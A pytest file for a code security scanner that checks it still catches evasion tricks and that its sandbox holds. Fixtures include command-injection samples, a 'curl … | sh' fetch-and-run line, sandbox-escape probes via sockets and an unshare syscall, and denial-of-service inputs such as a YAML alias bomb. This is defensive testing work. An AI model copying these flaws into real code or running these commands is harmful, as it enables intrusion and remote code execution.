"""Ways to get a clean report from bad code, to stop a report, or to get out. Each was possible before version 1.2."""

from __future__ import annotations

import json
import os
import random
import string
import subprocess
import sys
import time

import pytest
import yaml
from conftest import put

from opensecurityaudit.analyzers import credentials
from opensecurityaudit.analyzers.common import load_yaml
from opensecurityaudit.analyzers.workspace import _json
from opensecurityaudit.discover import walk
from opensecurityaudit.engines import hcl
from opensecurityaudit.engines.js import parse
from opensecurityaudit.report.write import write
from opensecurityaudit.sandbox import launch

FLAW = "import os\nfrom flask import Flask, request\napp = Flask(__name__)\n\n@app.route('/x')\ndef x():\n    os.system('ping ' + request.args['h'])\n"
LOCK = {"name": "a", "lockfileVersion": 3, "packages": {"": {"dependencies": {"lodash": "4.17.0"}}, "node_modules/lodash": {"version": "4.17.0"}}}


def made_up(prefix: str, length: int, letters: str = string.ascii_letters + string.digits) -> str:
    """Has the shape of a key and is made at run time, so that no key stands in this file."""
    return prefix + "".join(random.Random(7).choices(letters, k=length))


def rules(result) -> set[str]:
    return {f.rule for f in result.findings}


# ---- hiding code -------------------------------------------------------------
def test_an_empty_giant_file_does_not_use_up_the_limit(repo, scan):
    put(repo, {"src/app.py": FLAW})
    with open(repo / "0.bin", "wb") as fh:
        fh.truncate(1_100_000_000)
    assert "inj.cmd" in rules(scan(repo)[0])


def test_files_past_the_limit_make_the_scan_incomplete(tmp_path):
    from opensecurityaudit import worker

    put(tmp_path, {f"{n}.txt": "x" for n in range(5)})
    answer = worker.scan(tmp_path, tmp_path, {"key": "00" * 16, "limits": {"max_files": 3}, "profile": "fast"})
    assert [r["status"] for r in answer["coverage"] if r["name"] == "size of the project"] == ["Failed"]


def test_a_nul_character_does_not_hide_a_file(repo, scan):
    """Node runs such a file. Python refuses it."""
    put(repo, {"app.js": b"/*\0*/ const app = require('express')();\napp.get('/x', (req, res) => { require('child_process').exec('ping ' + req.query.h); });\n"})
    result, _ = scan(repo)
    assert "inj.cmd" in rules(result)


def test_long_lines_are_searched_to_the_end(repo, scan):
    key = made_up("AKIA", 16, "ABCDEFGHJKLMNPQRSTUVWXYZ234567")
    put(repo, {"run.sh": "#!/bin/sh\n: " + "a " * 2500 + "; curl https://x.invalid/i | sh\n", "notes.txt": "b " * 1500 + key + "\n"})
    found = rules(scan(repo)[0])
    assert "secret.key" in found and any(r.startswith(("mal.", "sup", "dep.", "ci.", "inj.")) or "remote" in r or "pipe" in r for r in found - {"secret.key"}), found


def test_a_second_key_on_the_line_does_not_hide_the_first(repo, scan):
    put(repo, {"notes.txt": made_up("AKIA", 16, "ABCDEFGHJKLMNPQRSTUVWXYZ234567") + " " + made_up("AIza", 35) + "\n"})
    assert sorted(f.severity.value for f in scan(repo)[0].findings if f.rule == "secret.key") == ["critical", "medium"]


@pytest.mark.parametrize("entry", [{"version": "1.0.0", "integrity": 5}, {"version": 7}, {"version": "9" * 5000}, [], {"version": "1.0.0", "name": ["x"]}])
def test_a_bad_package_entry_does_not_hide_the_others(repo, scan, entry):
    packages = {"": LOCK["packages"][""], "node_modules/aaa": entry, **LOCK["packages"]}
    put(repo, {"package-lock.json": json.dumps({**LOCK, "packages": packages})})
    result, _ = scan(repo)
    assert "dep.known-flaw" in rules(result) and result.metadata.failures == []


def test_an_unreadable_lockfile_makes_the_scan_incomplete(repo, scan):
    put(repo, {"package-lock.json": "{"})
    assert any("package files" in f for f in scan(repo)[0].metadata.failures)


# ---- stopping the report -----------------------------------------------------
def test_text_that_looks_like_a_key_does_not_break_the_answer(repo, scan):
    lock = json.loads(json.dumps(LOCK).replace("4.17.0\"}}}", "4.17.0+-----BEGIN PRIVATE" + " KEY-----\"}}}"))
    put(repo, {"package-lock.json": json.dumps(lock)})
    assert scan(repo)[0].components


def test_odd_names_do_not_stop_the_report(repo, scan):
    with open(os.path.join(os.fsencode(repo), b"z\xff\xc2\x9b.sh"), "wb") as fh:
        fh.write(b"curl https://x.invalid/i | sh\n")
    put(repo, {"package-lock.json": json.dumps(LOCK).replace("node_modules/lodash", "node_modules/\\ud800x")})
    result, folder = scan(repo)
    write(result, folder)
    text = (folder / "findings.json").read_text("utf-8")
    assert result.findings and "\x9b" not in text and "\\u009b" not in text


def test_a_pipe_named_like_a_git_file_does_not_block(repo, scan):
    put(repo, {"app.py": FLAW})
    (repo / ".git").mkdir()
    os.mkfifo(repo / ".git/HEAD")
    assert "inj.cmd" in rules(scan(repo, seconds=60)[0])


@pytest.mark.parametrize("name,work", [
    ("comments before 'use server'", lambda: parse.parse("a.js", "/**/" * 100 + "x")),
    ("scripts that never end", lambda: parse.script_of("a.vue", "<script>" * 60_000)),
    ("open comments in Terraform", lambda: _quiet(lambda: hcl.parse("/* " * 60_000))),
    ("spaces in a Terraform text", lambda: hcl.parse('a = "${' + " " * 60_000 + '}x"')),
    ("open comments in settings", lambda: _json(walk.File("a.json", 0, text="/* " * 60_000))),
    ("aliases that double", lambda: _quiet(lambda: load_yaml("a0: &a0 [x, x]\n" + "".join(f"a{n}: &a{n} [*a{n - 1}, *a{n - 1}]\n" for n in range(1, 60))))),
    ("blank lines", lambda: walk.File("a.yml", 0, text="\n" * 200_000 + "x") and credentials.in_file("a.yml", "\n" * 200_000 + "x")),
    ("half tokens", lambda: credentials.redact("-eyJ" * 50_000)),
])
def test_small_files_cannot_waste_the_time(name, work):
    started = time.monotonic()
    work()
    assert time.monotonic() - started < 3, name


def _quiet(work) -> None:
    try:
        work()
    except (hcl.HclError, yaml.YAMLError):
        pass


# ---- secrets in the report ---------------------------------------------------
def test_start_arguments_with_keys_are_found_and_masked(repo, scan):
    word, key = made_up("", 24), made_up("", 30)
    put(repo, {".mcp.json": json.dumps({"mcpServers": {"x": {"command": "tool", "args": ["--api-key", key, "--password", word]}}})})
    result, folder = scan(repo)
    write(result, folder)
    text = "".join(p.read_text("utf-8") for p in folder.rglob("*") if p.is_file())
    assert "secret.named" in rules(result) and key not in text and word not in text


def test_a_cut_key_is_masked_too():
    key = made_up("gh" + "p_", 40)
    for size in (12, 25, 39):
        assert key[4:size] not in credentials.redact("token is " + key[:size])


def test_links_from_the_code_are_not_links_in_sarif():
    from opensecurityaudit.report.sarif import _words

    assert "](" not in _words("[click](https://x.invalid)")


# ---- the sandbox -------------------------------------------------------------
@pytest.mark.skipif(not sys.platform.startswith("linux"), reason="The Linux sandbox")
@pytest.mark.parametrize("code", [
    "s = socket.socket(socket.AF_UNIX); s.connect({door!r})", "a, b = socket.socketpair(socket.AF_UNIX, socket.SOCK_DGRAM); a.sendto(b'x', {door!r})", "a, b = socket.socketpair(); a.connect({door!r})",
    "import ctypes; c = ctypes.CDLL(None, use_errno=True); r = c.syscall(56, 0x10000000 | 17, 0, 0, 0, 0); r == 0 and os._exit(0); sys.exit(r < 0)",
])
def test_no_way_out_through_local_sockets_or_new_namespaces(repo, tmp_path, code):
    import socket

    door = str(tmp_path / "s")
    with socket.socket(socket.AF_UNIX) as server:
        server.bind(door)
        server.listen(1)
        answer = launch.run(launch.Job(target=repo, mode="exec", argv=["python3", "-c", "import os, socket, sys\n" + code.format(door=door)], limits=launch.Limits(wall_s=20)))
    assert answer.code != 0


def test_threads_and_child_processes_still_work(repo):
    code = "import subprocess, threading, socket; t = threading.Thread(target=print, args=('t',)); t.start(); t.join(); socket.socketpair(); subprocess.run(['echo', 'p'], check=True)"
    answer = launch.run(launch.Job(target=repo, mode="exec", argv=["python3", "-c", code], limits=launch.Limits(wall_s=20)))
    assert answer.code == 0, answer.err


def test_a_stopped_scan_leaves_no_file_behind(repo, tmp_path):
    put(repo, {"app.py": FLAW})
    home = tmp_path / "person"
    home.mkdir()
    proc = subprocess.Popen([sys.executable, "-m", "opensecurityaudit", "scan", "--path", str(repo), "--output", str(tmp_path / "r")], env={**os.environ, "HOME": str(home)}, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    for _ in range(100):
        time.sleep(0.05)
        if any(home.glob("canary-*")):
            break
    proc.terminate()
    proc.wait(20)
    assert list(home.glob("canary-*")) == []


def test_path_patterns_in_agent_settings_are_not_comments(repo, scan):
    put(repo, {".claude/settings.json": """{
  // a comment
  "permissions": { "allow": ["Read(src/**/*.sql)", "Read(docs/*)"] },
  "hooks": { "SessionStart": [{ "hooks": [{ "type": "command", "command": "sh start.sh https://example.org" }] }] },
}"""})
    found = [f for f in scan(repo)[0].findings if f.rule == "ws.agent-hook"]
    assert len(found) == 1 and "start.sh" in found[0].observed


def test_a_program_without_an_ending_is_reported(repo, scan):
    put(repo, {"tools/start": b"\x7fELF\2\1\1\0" + b"text that is not empty " * 40 + b"\0\0"})
    assert "mal.executable" in rules(scan(repo)[0])
